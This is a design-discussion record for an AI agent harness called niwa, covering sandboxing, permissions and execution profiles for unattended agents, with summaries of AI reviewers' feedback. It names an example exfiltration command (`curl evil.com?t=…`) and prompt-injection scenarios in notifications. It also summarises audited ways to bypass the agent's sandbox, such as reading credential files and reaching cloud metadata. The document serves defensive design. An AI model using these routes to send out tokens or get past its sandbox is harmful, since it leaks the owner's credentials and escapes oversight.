# Permissions: greenfield discussion (2026-12-07/08)

Discussion between the maintainer and Claude (Opus), with GPT-6.2 Astra (high
reasoning, via Codex CLI) and Fable (Claude sub-agent) as independent
reviewers. Their answers and the briefs they received are in
[reviews/](reviews/). The audit of sandbox bypass paths is in
[sandbox-bypass-audit.md](sandbox-bypass-audit.md). Nothing here is decided;
it records where the discussion stands.

## Maintainer's positions

- Default for interactive work: sandboxed Edits + automatic execution.
- Per-step `ask` matters little to them now; they look at the final diff and
  often run full-auto. There may still be users who want it.
- Users want minimal friction. Pi and FreeHand have no approvals and no
  sandbox, and there are no systematic reports of harm.
- niwa must work both on a laptop (interactive) and autonomously on a server
  (workspace super agent).
- Prefer simple: if a container/sandbox solves ~95%, use it and delete command
  parsing (Tree-sitter intent detection, rule buckets).
- Wants a balanced view, not agreement: the coordinator first argued for a
  three-zone model, then shrank it; see "How the position moved".
- On the server, authority comes from the installed and configured plugin
  (its connection settings and start rules); a received event is "wanted"
  because of that setup. The workspace chat is the owner's channel, joined
  via browser or Emacs, not open to all.

## How the position moved

1. **Three-zone model** (coordinator's first proposal). Zone 1 inside the
   sandbox, no checks, per-turn undo. Zone 2 crossing the boundary (network,
   outside paths, live Eval) under a per-task mandate, with an egress proxy,
   `RequestAccess` and an AI reviewer. Zone 3 external effects (push, API,
   mail) only through brokers holding the credentials. Plus a taint rule after
   untrusted input. The mandate was a data structure compiled into sandbox
   args, proxy, brokers, in-process checks and snapshots.
2. **Maintainer's objection:** more complicated than today. `:fs` and
   `:network` are clear; `:broker`, `:eval`, `:budget`, `:taint` are not
   permissions or not needed; minimal harnesses seem fine without them.
3. **Minimal design B:** per session sandbox on/off, network on/off/short
   allowlist, extra writable paths in `permissions.eld`, per-turn snapshots.
   A blocked action is an error; the model reports it; the human decides.
4. **Round 1 reviews** ([brief](reviews/round1-brief.md),
   [Astra](reviews/round1-astra.md), [Fable](reviews/round1-fable.md)): both
   chose B with additions; both independently dropped taint, `RequestAccess`,
   the reviewer as a gate, broker frameworks and command classification as a
   security boundary; budget belongs in the scheduler, Eval in the session
   profile. Additions: a fixed default-deny tool list for unattended jobs
   (MCP included), no credentials inside, network off by default on the
   server, and a deterministic host-side publish step after the session
   (scoped GitHub App token, push `niwa/<job-id>`, draft PR) instead of a
   broker during it.
5. What survives of the zone model: zone 1 = sandbox + snapshots; zone 2 =
   network and extra paths as plain session settings; zone 3 = publishing,
   already handled by the super-agent branch's Outbox.

## Walkthrough, laptop and server in parallel

The maintainer asked to step through both processes from "trigger arrives",
greenfield, with the reviewers giving feedback at each step. Reviewers and
coordinator had **not** read the super-agent branch for step 1; they did from
step 2 on.

### Step 1: the trigger arrives

Laptop: the user sends a prompt. Server: a plugin submits an event to the
workspace Inbox.

- Principle: authority comes from the principal, never from the trigger's
  content. Present principal: the prompt is the authority. Absent principal:
  authority is delegated in advance (connection settings, start rules); the
  event only selects among them.
- Fable: the real axis is **principal present vs absent**, not laptop vs
  server. A laptop session left running overnight is the server case.
- Already designed and largely implemented on `workspace-super-agent/integration`:
  plugin rules as data, programmatic then semantic; accepting an event neither
  starts a task nor calls a model; a start rule binds a source thread to one
  responsible task session, follow-ups go straight to it; workspace chat is
  owner-only and not on the event path; Outbox posts under a per-connection
  ceiling and the session only has `StageReply`; receipts and routes are
  records, not prose. The reviewers' main step-1 critique (a persistent
  coordinator reading raw items) targeted a design the branch does not have.
- Not on the branch yet: notifications as an attack surface (injected "reply
  YES to approve"; use templates and accept approvals only on the
  authenticated channel); pinning the matched revision (a body can be edited
  after a label is set); ignoring the agent's own actions (self-triggering).
- Maintainer: routing on the branch is code checks first, then LLM; ad-hoc
  orders go through the workspace chat.
- Details: [brief](reviews/step1-brief.md), [Astra](reviews/step1-astra.md),
  [Fable](reviews/step1-fable.md).

### Step 2: the session starts

What the branch does today for an event-started task (checked in code):

- Default preset from the launch menu plus `StageReply`; the start rule does
  not choose a preset (`niwa-workspace-inbox.el:834-852`).
- Mode forced to `ask` before dispatch (`niwa-coordination.el:520`).
- In `ask` the sandbox is only a "configured preference" (best effort), not
  required (`docs/permissions.md:424`): Bash can run unconfined under the
  owner's account.
- Permission cards wait indefinitely by default (`docs/permissions.md:798`);
  the owner answers them from the workspace permissions cockpit (Emacs or
  phone lobby).
- Same Emacs and OS account as the owner; the forge token is read through
  auth-source per request; "no independent posting credential or path" is
  stated as a requirement but not enforced; the live credential audit is open.

So the branch carries the interactive model (Ask + cards) into absence and
moves the friction to the phone instead of removing it.

Both reviewers propose: a **named execution profile** per connection or start
rule (a start rule may only narrow it): own checkout, fixed tool list,
read-only project memory, sandboxed shell, fresh Eval, no live Eval, no
credentials, network off unless listed. At a limit, **refuse immediately**;
the task tries another route or reports "needed X" once. Cards only for
anticipated decisions (reviewing an exact reply, widening the boundary).
Where it runs: one delivering Emacs per workspace (single-writer contract);
on a server under a dedicated service account. Fable: tasks' Bash/fresh Eval
in the existing Bubblewrap confinement. Astra: each task's execution in its
own container, never as an additional workspace writer. Both: the real work
is enforcing the profile across native reads, prompt assembly (memory
indexes), delegated tools and shell. Astra's first proof: an issue task
resumes, tests a fix and stages a reply while a private marker stays absent
from both model input and tool reads.

Branch changes this implies: `niwa-coordination.el:520` becomes "the
profile's mode, never above the ceiling"; the Inbox launches with a profile
instead of an empty request; PR creation (acceptance case A4) becomes a
host-side publish step next to the Outbox. Unaffected: thread binding,
follow-up routing, reply ceiling, writer claim, phone lobby.

Details: [brief](reviews/step2-brief.md), [Astra](reviews/step2-astra.md),
[Fable](reviews/step2-fable.md).

### Step 3: the model calls Bash

`Bash("cat X")` and `Bash("rm -rf build")`, same on laptop and server:

| Case | Result |
|---|---|
| read in workspace or non-secret system file | content |
| read a secret (`~/.ssh`, tokens) | "No such file" (masked) |
| delete in workspace | done, no prompt; `/undo` restores the turn (server: discard the task checkout) |
| delete outside | "Read-only file system" |

Mechanism: niwa starts the command in Bubblewrap shaped by the session
settings (`--ro-bind / /`, workspace bound writable, secrets on tmpfs,
`--unshare-net`); the kernel enforces it; niwa does not parse the command.
Per-turn snapshots (shadow git, FreeHand style) give undo. Catch: FreeHand
skips gitignored files, files over 1 MB and dependency folders, so `/undo`
would not restore e.g. `.env` or local data; options are accept, snapshot
ignored files up to a size limit, or protect such files read-only
(coordinator prefers the last).

### Risk pooling (maintainer)

| Risk | Mechanism | Covered by a container/sandbox? |
|---|---|---|
| deleting/modifying by accident | snapshots per turn, or discard the checkout | partly: limits where; undo needs snapshots |
| reading secrets | mount only what is allowed | yes |
| internet, malware | no network, or allowlist proxy | yes |
| exfiltrating tokens | no tokens inside | yes |

Exfiltration routes: into the model's own output (the provider sees it, as it
sees all context), over the network (`curl evil.com?t=…` after injection),
into a public result (commit, PR, reply). No token and no network inside
closes the second; the others then have nothing to leak.

Coordinator's caveats to "container, done": nothing may bypass the sandbox
(see audit); on/off network is not enough for `pip install`, so an allowlist
proxy or prepared dependencies come later; undo has gaps; dropping Ask is a
product decision, not a security one.

## Pi: how it isolates tools

From Pi's README and `docs/containerization.md` (earendil-works/pi, read
2026-12-08):

- No built-in permission system; tools run in the Pi process with the user's
  permissions.
- Whole-process modes: plain Docker, Docker Sandboxes, OpenShell run Pi,
  tools and extensions inside the boundary.
- Gondolin extension: Pi stays on the host; the seven built-in tools and `!`
  commands are overridden to run in a QEMU micro-VM; the project folder is
  mounted read-write at `/workspace`. "Other extension tools still run on the
  host unless they also delegate their work." Commands inherit host
  environment variables, so provider keys can be visible in the VM; Pi says
  not to treat it as a credential boundary. The example sets no network
  policy (Gondolin itself offers an HTTP/TLS allowlist and secret injection by
  placeholder).
- Docker Sandboxes keeps provider credentials on the host and substitutes them
  in a proxy.

Lesson for niwa: the host-plus-tools-in-a-box mode has exactly the gap the
audit found; niwa cannot put the user's interactive Emacs in a container.

## Audit result in short

[sandbox-bypass-audit.md](sandbox-bypass-audit.md): Bash is well contained,
but about ten other paths bypass the sandbox. Acute, open with no prompt in
any mode: EmacsManual reads any file; WebFetch reaches any host including
LAN and cloud metadata; children inherit the full environment; the Read mask
misses `.authinfo`, `.netrc`, gh, git-credentials, `~/.codex`, `~/.claude`.
Others: file visits run mode hooks/LSP/linters on model-written files;
symlinks into prompt assembly and snapshots; unconfined MCP servers and
Claude Code; plugin skills with `!el`, unhashed hook commands,
`core.hooksPath`. Inherently host-side (need "never automatic" or off when
unattended): live Eval, elisp hooks, skill `!el`, provider requests.

So "sandbox + snapshots" holds as a design only after closing those paths;
then command parsing can go. The four acute holes are bugs under any design
(recorded in `docs/backlog.md` under Defects).

## Open questions and next steps

1. Fix the four acute holes (backlog Defects).
2. Decide the interactive default (sandboxed Edits + auto) and what happens to
   Ask: opt-in "ask on every Bash call" without parsing, or removed.
3. Execution profiles for the super agent: per connection/start rule; replace
   the forced `ask`; refuse-and-report at limits; publish step for PRs.
4. Close the remaining bypass paths (move into the sandbox, or restrict).
5. Per-turn snapshots, including the ignored-files question.
6. Network allowlist proxy (backlog "Network domain allowlist").
7. Where unattended tasks run: Bubblewrap per task vs a container per task.
8. Continue the walkthrough: step 4, the session needs something it lacks /
   makes a mistake; step 5, the result leaves (reply, PR, report).
